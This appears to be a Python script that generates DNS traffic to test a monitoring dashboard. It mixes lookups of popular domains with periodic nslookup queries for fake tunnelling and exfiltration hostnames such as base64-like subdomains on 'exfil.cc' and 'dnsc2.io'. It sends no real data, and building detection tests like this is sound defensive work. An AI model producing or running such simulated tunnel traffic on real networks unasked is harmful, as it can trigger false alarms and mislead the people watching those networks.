import socket
import time
import random
import subprocess

LEGIT = [
    'google.com', 'github.com', 'youtube.com', 'amazon.com',
    'reddit.com', 'twitter.com', 'netflix.com', 'discord.com',
    'stackoverflow.com', 'linkedin.com', 'twitch.tv', 'spotify.com',
]

TUNNEL = [
    'aGVsbG8gd29ybGQ.tunnel.io',
    'AAABBBCCCDDDEEE.exfil.cc',
    'xk2q8rp7mZzABC.dnsc2.io',
    'chunk1data.iodine.net',
]

print("[*] Generating DNS traffic... watch your dashboard!")
print("[*] Press Ctrl+C to stop\n")

count = 0
while True:
    
    domain = random.choice(LEGIT)
    try:
        socket.getaddrinfo(domain, None)
        count += 1
        print(f"[{count}] Queried: {domain}")
    except Exception as e:
        print(f"[!] Failed: {domain} -> {e}")

    if count % 5 == 0:
        tunnel = random.choice(TUNNEL)
        subprocess.Popen(
            ['nslookup', tunnel, '8.8.8.8'],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        print(f"[{count}] Tunnel query: {tunnel}")

    time.sleep(0.5)